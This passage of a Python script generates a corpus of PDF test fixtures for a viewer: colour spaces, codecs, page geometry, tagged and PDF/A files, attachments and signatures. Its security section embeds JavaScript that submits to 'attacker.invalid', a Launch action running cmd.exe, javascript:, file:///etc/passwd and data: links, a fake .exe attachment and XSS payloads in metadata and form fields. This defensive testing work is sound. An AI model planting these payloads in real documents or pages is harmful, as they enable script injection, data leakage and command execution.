    d = ImageDraw.Draw(im)
    for y in range(h):
        d.line([(0, y), (w, y)], fill=(y * 4 % 256, 128, 255 - y * 4 % 256))
    d.ellipse([8, 8, w - 8, h - 8], fill=(240, 200, 0))
    return im.convert(mode) if mode != 'RGB' else im


def img_page(pdf, xobjs, label):
    f = helv(pdf)
    ops = text_ops(f'Compat {label}')
    for i, name in enumerate(xobjs):
        x, y = 72 + (i % 4) * 130, 520 - (i // 4) * 140
        ops += f'q 120 0 0 120 {x} {y} cm /{name} Do Q\n'.encode()
    add_page(pdf, ops, {'/Font': Dictionary(F1=f), '/XObject': Dictionary({'/' + k: v for k, v in xobjs.items()})})


pdf = pikepdf.new()
im = rgb_img()
x = {}
x['ICC'] = pdf.make_stream(zlib.compress(im.tobytes()), Type=Name.XObject, Subtype=Name.Image, Width=64, Height=64, BitsPerComponent=8,
                           ColorSpace=Array([Name.ICCBased, pdf.make_stream(srgb, N=3)]), Filter=Name.FlateDecode)
cm = io.BytesIO()
rgb_img(mode='CMYK').save(cm, 'JPEG', quality=80)
x['CMYKJPEG'] = pdf.make_stream(cm.getvalue(), Type=Name.XObject, Subtype=Name.Image, Width=64, Height=64, BitsPerComponent=8,
                                ColorSpace=Name.DeviceCMYK, Filter=Name.DCTDecode, Decode=Array([1, 0, 1, 0, 1, 0, 1, 0]))
lab = rgb_img().convert('LAB')
x['Lab'] = pdf.make_stream(lab.tobytes(), Type=Name.XObject, Subtype=Name.Image, Width=64, Height=64, BitsPerComponent=8,
                           ColorSpace=Array([Name.Lab, Dictionary(WhitePoint=Array([0.9505, 1.0, 1.089]), Range=Array([-128, 127, -128, 127]))]))
pal = rgb_img().convert('P', palette=Image.ADAPTIVE, colors=16)
palette = bytes(pal.getpalette()[: 16 * 3])
x['Indexed'] = pdf.make_stream(pal.tobytes(), Type=Name.XObject, Subtype=Name.Image, Width=64, Height=64, BitsPerComponent=8,
                               ColorSpace=Array([Name.Indexed, Name.DeviceRGB, 15, pikepdf.String(palette)]))
sixteen = b''.join(struct.pack('>HHH', r * 257, g * 257, b * 257) for r, g, b in im.getdata())
x['RGB16'] = pdf.make_stream(zlib.compress(sixteen), Type=Name.XObject, Subtype=Name.Image, Width=64, Height=64, BitsPerComponent=16,
                             ColorSpace=Name.DeviceRGB, Filter=Name.FlateDecode)
alpha = Image.new('L', (64, 64))
ImageDraw.Draw(alpha).ellipse([0, 0, 63, 63], fill=255)
x['SMask'] = pdf.make_stream(zlib.compress(im.tobytes()), Type=Name.XObject, Subtype=Name.Image, Width=64, Height=64, BitsPerComponent=8,
                             ColorSpace=Name.DeviceRGB, Filter=Name.FlateDecode,
                             SMask=pdf.make_stream(zlib.compress(alpha.tobytes()), Type=Name.XObject, Subtype=Name.Image, Width=64, Height=64,
                                                   BitsPerComponent=8, ColorSpace=Name.DeviceGray, Filter=Name.FlateDecode))
sep = Array([Name.Separation, Name.Spot1, Name.DeviceCMYK,
             Dictionary(FunctionType=2, Domain=Array([0, 1]), C0=Array([0, 0, 0, 0]), C1=Array([0, 0.6, 1, 0]), N=1)])
x['Separation'] = pdf.make_stream(zlib.compress(im.convert('L').tobytes()), Type=Name.XObject, Subtype=Name.Image, Width=64, Height=64,
                                  BitsPerComponent=8, ColorSpace=sep, Filter=Name.FlateDecode)
img_page(pdf, x, 'colour spaces: ICC, CMYK JPEG, Lab, Indexed, 16-bit, SMask, Separation')
pdf.pages[0].contents_add(pdf.make_stream(b'BI /W 8 /H 8 /BPC 8 /CS /G ID ' + bytes(range(0, 256, 4)) + b' EI'), prepend=False)
save(pdf, 'images-colourspaces.pdf')
entry('images-colourspaces.pdf', 'images', 'ICCBased, CMYK DCT, Lab, Indexed, 16-bit, SMask alpha, Separation, inline image')

# Compressed bitonal / wavelet codecs: JPX, CCITT G4, JBIG2 (MMR generic region).
pdf = pikepdf.new()
x = {}
jp = io.BytesIO()
rgb_img(128, 128).save(jp, 'JPEG2000')
x['JPX'] = pdf.make_stream(jp.getvalue(), Type=Name.XObject, Subtype=Name.Image, Width=128, Height=128, Filter=Name.JPXDecode)
bw = Image.new('1', (128, 128), 1)
d = ImageDraw.Draw(bw)
d.rectangle([16, 16, 111, 111], outline=0, width=6)
d.line([(16, 16), (111, 111)], fill=0, width=6)
tf = io.BytesIO()
bw.save(tf, 'TIFF', compression='group4', tiffinfo={278: 128})
tf.seek(0)
tim = Image.open(tf)
off, cnt = tim.tag_v2[273][0], tim.tag_v2[279][0]
g4 = tf.getvalue()[off:off + cnt]
photometric = tim.tag_v2.get(262, 0)
x['CCITT'] = pdf.make_stream(g4, Type=Name.XObject, Subtype=Name.Image, Width=128, Height=128, BitsPerComponent=1, ColorSpace=Name.DeviceGray,
                             Filter=Name.CCITTFaxDecode, DecodeParms=Dictionary(K=-1, Columns=128, Rows=128, BlackIs1=bool(photometric == 1)))


def seg(num, typ, data, page=1):
    return struct.pack('>IBBB', num, typ, 0, page) + struct.pack('>I', len(data)) + data


jb2 = seg(0, 48, struct.pack('>IIIIBH', 128, 128, 0, 0, 0, 0))
jb2 += seg(1, 38, struct.pack('>IIIIB', 128, 128, 0, 0, 0) + b'\x01' + g4)
x['JBIG2'] = pdf.make_stream(jb2, Type=Name.XObject, Subtype=Name.Image, Width=128, Height=128, BitsPerComponent=1, ColorSpace=Name.DeviceGray,
                             Filter=Name.JBIG2Decode)
img_page(pdf, x, 'codecs: JPX, CCITT G4, JBIG2')
save(pdf, 'images-codecs.pdf')
entry('images-codecs.pdf', 'images', 'JPXDecode (JPEG 2000), CCITTFaxDecode G4, JBIG2Decode (MMR generic region)')

# ── 8. page geometry ────────────────────────────────────────────────────────

pdf = pikepdf.new()
f = helv(pdf)
for rot in (0, 90, 180, 270):
    add_page(pdf, text_ops(f'Compat rotate {rot}'), {'/Font': Dictionary(F1=f)}, Rotate=rot)
add_page(pdf, text_ops('Compat odd boxes', x=-100, y=100), {'/Font': Dictionary(F1=f)}, mediabox=(-200, -300, 412, 492),
         CropBox=Array([-150, -250, 300, 400]), BleedBox=Array([-180, -280, 400, 480]), TrimBox=Array([-140, -240, 290, 390]))
add_page(pdf, text_ops('Compat rotate 45 invalid'), {'/Font': Dictionary(F1=f)}, Rotate=45)
add_page(pdf, text_ops('Compat inverted mediabox'), {'/Font': Dictionary(F1=f)}, mediabox=(612, 792, 0, 0))
add_page(pdf, text_ops('Compat cropbox outside', y=100), {'/Font': Dictionary(F1=f)}, CropBox=Array([700, 900, 800, 1000]))
save(pdf, 'pages-rotate-boxes.pdf')
entry('pages-rotate-boxes.pdf', 'geometry', '/Rotate 0/90/180/270/45, negative-origin MediaBox + Crop/Bleed/Trim, inverted MediaBox, CropBox outside', pages=8, text='Compat rotate 90')

pdf = pikepdf.new()
f = helv(pdf)
add_page(pdf, text_ops('Compat huge page', x=100, y=14000, size=200), {'/Font': Dictionary(F1=f)}, mediabox=(0, 0, 14400, 14400))
add_page(pdf, text_ops('Compat userunit', size=4, y=20, x=2), {'/Font': Dictionary(F1=f)}, mediabox=(0, 0, 200, 200), UserUnit=75)
add_page(pdf, b'BT /F1 1 Tf 0 1 Td (Compat) Tj ET', {'/Font': Dictionary(F1=f)}, mediabox=(0, 0, 3, 3))
save(pdf, 'pages-huge-tiny.pdf')
entry('pages-huge-tiny.pdf', 'geometry', '14400×14400 pt page, UserUnit 75, 3×3 pt page', pages=3, text='huge page')

# ── 9. tagged / PDF/A / attachments / outlines ──────────────────────────────

pdf = pikepdf.new()
f = helv(pdf)
page = add_page(pdf, b'/P <</MCID 0>> BDC ' + text_ops('Compat tagged paragraph') + b' EMC /Artifact BMC 0 0 1 RG 72 690 m 540 690 l S EMC', {'/Font': Dictionary(F1=f)}, StructParents=0)
root = pdf.make_indirect(Dictionary(Type=Name.StructTreeRoot))
docel = pdf.make_indirect(Dictionary(Type=Name.StructElem, S=Name.Document, P=root))
para = pdf.make_indirect(Dictionary(Type=Name.StructElem, S=Name.P, P=docel, Pg=page.obj, K=0, Alt=String('A tagged paragraph')))
docel.K = Array([para])
root.K = docel
root.ParentTree = pdf.make_indirect(Dictionary(Nums=Array([0, Array([para])])))
root.ParentTreeNextKey = 1
pdf.Root.StructTreeRoot = root
pdf.Root.MarkInfo = Dictionary(Marked=True)
pdf.Root.Lang = String('en-GB')
pdf.Root.ViewerPreferences = Dictionary(DisplayDocTitle=True)
pdf.docinfo['/Title'] = 'Compat tagged'
save(pdf, 'tagged.pdf')
entry('tagged.pdf', 'structure', 'tagged PDF (StructTreeRoot, MCIDs, artifacts, /Lang)', text='tagged paragraph')

pdf = pikepdf.new()
tt = pdf.make_stream(ttf, Length1=len(ttf))
fd = pdf.make_indirect(Dictionary(Type=Name.FontDescriptor, FontName=Name('/ABCDEF+Arimo'), Flags=32, FontBBox=Array([-200, -300, 1200, 1000]),
                                  ItalicAngle=0, Ascent=905, Descent=-212, CapHeight=716, StemV=80, FontFile2=tt))
fnt = pdf.make_indirect(Dictionary(Type=Name.Font, Subtype=Name.TrueType, BaseFont=Name('/ABCDEF+Arimo'), FirstChar=32, LastChar=126,
                                   Widths=Array([int(w) for w in widths.split()]), Encoding=Name.WinAnsiEncoding, FontDescriptor=fd))
add_page(pdf, text_ops('Compat PDF/A-1b archive'), {'/Font': Dictionary(F1=fnt)})
with pdf.open_metadata(set_pikepdf_as_editor=False) as meta:
    meta['pdfaid:part'] = '1'
    meta['pdfaid:conformance'] = 'B'
    meta['dc:title'] = 'Compat PDF/A'
pdf.Root.OutputIntents = Array([Dictionary(Type=Name.OutputIntent, S=Name.GTS_PDFA1, OutputConditionIdentifier=String('sRGB'),
                                           DestOutputProfile=pdf.make_stream(srgb, N=3))])
save(pdf, 'pdfa-1b.pdf', force_version='1.4', object_stream_mode=pikepdf.ObjectStreamMode.disable)
entry('pdfa-1b.pdf', 'structure', 'PDF/A-1b claim: XMP pdfaid, sRGB OutputIntent, embedded fonts', text='PDF/A-1b', embeddedFont='Arimo')

doc = fitz.open()
p = doc.new_page()
p.insert_text((72, 72), 'Compat attachments and outline', fontsize=14)
p2 = doc.new_page()
p2.insert_text((72, 72), 'Compat chapter two', fontsize=14)
doc.embfile_add('data.csv', b'a,b\n1,2\n', filename='data.csv', desc='CSV data')
doc.embfile_add('evil.exe', b'MZ\x90\x00 not really', filename='evil.exe', desc='an executable that must never auto-open')
doc.set_toc([[1, 'Chapter one', 1], [2, 'Section 1.1', 1], [1, 'Chapter two', 2]])
doc.set_page_labels([{'startpage': 0, 'prefix': 'A-', 'style': 'r', 'firstpagenum': 1}])
doc.save(os.path.join(OUT, 'attachments-outline.pdf'))
entry('attachments-outline.pdf', 'structure', 'embedded files (incl. .exe), outline tree, page labels', pages=2, attachments=2)

# ── 10. actions / JavaScript (must never run) ───────────────────────────────

pdf = simple_doc('actions')
js = pdf.make_indirect(Dictionary(S=Name.JavaScript, JS=String('app.alert("compat-js-ran"); this.submitForm("https://attacker.invalid/");')))
pdf.Root.OpenAction = js
pdf.Root.Names = Dictionary(JavaScript=Dictionary(Names=Array([String('init'), pdf.make_indirect(Dictionary(S=Name.JavaScript, JS=String('app.launchURL("https://attacker.invalid/doc-js");')))])))
pdf.Root.AA = Dictionary(WC=Dictionary(S=Name.JavaScript, JS=String('app.alert("will close")')))
pg = pdf.pages[0]
pg.AA = Dictionary(O=Dictionary(S=Name.JavaScript, JS=String('app.alert("page open")')))
links = []
for i, (label, action) in enumerate([
    ('javascript: URI', Dictionary(S=Name.URI, URI=String('javascript:alert(document.domain)'))),
    ('file: URI', Dictionary(S=Name.URI, URI=String('file:///etc/passwd'))),
    ('data: URI', Dictionary(S=Name.URI, URI=String('data:text/html,<script>alert(1)</script>'))),
    ('Launch', Dictionary(S=Name.Launch, F=String('calc.exe'), Win=Dictionary(F=String('cmd.exe'), P=String('/c calc')))),
    ('JavaScript action', Dictionary(S=Name.JavaScript, JS=String('app.alert("link js")'))),
    ('GoToR remote', Dictionary(S=Name.GoToR, F=String('other.pdf'), D=Array([0, Name.Fit]))),
    ('SubmitForm', Dictionary(S=Name.SubmitForm, F=Dictionary(FS=Name.URL, F=String('https://attacker.invalid/submit')))),
    ('ImportData', Dictionary(S=Name.ImportData, F=String('data.fdf'))),
]):
    y = 600 - i * 40
    pg.contents_add(pdf.make_stream(text_ops(f'Link {i}: {label}', y=y + 8, size=12)))
    links.append(pdf.make_indirect(Dictionary(Type=Name.Annot, Subtype=Name.Link, Rect=Array([72, y, 400, y + 28]), Border=Array([0, 0, 1]), A=action)))
pg.Annots = Array(links)
save(pdf, 'actions-javascript.pdf')
entry('actions-javascript.pdf', 'security', 'OpenAction/Names/AA JavaScript, Launch, javascript:/file:/data: URIs, GoToR, SubmitForm', links=len(links))

# HTML-injection payloads in every user-visible string.
X = '<img src=x onerror="window.__xss=(window.__xss||0)+1">'
doc = fitz.open()
p = doc.new_page()
p.insert_text((72, 72), 'Compat injection payloads', fontsize=14)
a = p.add_text_annot((72, 100), 'contents ' + X)
a.set_info(title='author ' + X, subject='subject ' + X, content='contents ' + X)
a.update()
a = p.add_freetext_annot(fitz.Rect(72, 130, 400, 160), 'freetext ' + X, fontsize=9)
a.set_info(title='ft-author ' + X)
a.update()
a = p.add_highlight_annot(fitz.Rect(72, 60, 300, 76))
a.set_info(title='hl ' + X, content='hl ' + X)
a.update()
w = fitz.Widget()
w.field_type = fitz.PDF_WIDGET_TYPE_TEXT
w.field_name = 'field<img>'
w.field_label = 'tooltip ' + X
w.rect = fitz.Rect(72, 200, 400, 230)
w.field_value = 'value ' + X
p.add_widget(w)
w = fitz.Widget()
w.field_type = fitz.PDF_WIDGET_TYPE_COMBOBOX
w.field_name = 'choice'
w.rect = fitz.Rect(72, 240, 400, 270)
w.choice_values = ['opt ' + X, 'plain']
w.field_value = 'plain'
p.add_widget(w)
doc.set_toc([[1, 'bookmark ' + X, 1], [2, 'child </script><script>window.__xss=99</script>', 1]])
doc.set_metadata({'title': 'title ' + X, 'author': 'author ' + X, 'subject': 'subject ' + X, 'keywords': 'kw ' + X, 'creator': X, 'producer': X})
doc.embfile_add('att' + X, b'payload', filename='file ' + X + '.txt', desc='desc ' + X)
doc.save(os.path.join(OUT, 'xss-payloads.pdf'))
entry('xss-payloads.pdf', 'security', 'HTML/script payloads in annotation contents/titles, form values/options, bookmarks, metadata, attachment names')

# ── 11. signatures (pyHanko, harness-only) ──────────────────────────────────

try:
    from pyhanko.pdf_utils.incremental_writer import IncrementalPdfFileWriter
    from pyhanko.sign import signers, fields
    from pyhanko.sign.fields import MDPPerm
    import logging
    logging.disable(logging.WARNING)
    signer = signers.SimpleSigner.load_pkcs12(os.path.join(FIXTURES, 'test-signer.p12'), passphrase=b'casual-pdf')

    def pyhanko_sign(src_name, out_name, certify=False):
        with open(os.path.join(OUT, src_name), 'rb') as inf:
            w = IncrementalPdfFileWriter(inf, strict=False)
            meta = signers.PdfSignatureMetadata(field_name='Sig1', certify=certify,
                                                docmdp_permissions=MDPPerm.FILL_FORMS if certify else None,
                                                md_algorithm='sha256')
            out = io.BytesIO()
            signers.sign_pdf(w, meta, signer=signer, output=out,
                             new_field_spec=fields.SigFieldSpec('Sig1', box=(72, 72, 272, 132)) if certify else None)
            write(out_name, out.getvalue())

    pyhanko_sign('v14.pdf', 'signed-approval.pdf')
    entry('signed-approval.pdf', 'signatures', 'approval signature (PKCS#7 detached, invisible), classic xref', signed=True)
    pyhanko_sign('v14.pdf', 'signed-certified.pdf', certify=True)
    entry('signed-certified.pdf', 'signatures', 'certified (DocMDP P=2) visible signature', signed=True, certified=True)
    pyhanko_sign('objstm-xrefstream.pdf', 'signed-xrefstream.pdf')
    entry('signed-xrefstream.pdf', 'signatures', 'signature over an object-stream / xref-stream base', pages=3, signed=True)
except Exception as e:  # pragma: no cover — pyHanko optional
    print('pyHanko unavailable, skipping signed fixtures:', e, file=sys.stderr)

with open(os.path.join(OUT, 'manifest.json'), 'w') as f:
    json.dump(MANIFEST, f, indent=1, ensure_ascii=False)
print(f'corpus: {len(MANIFEST)} files → {OUT}')
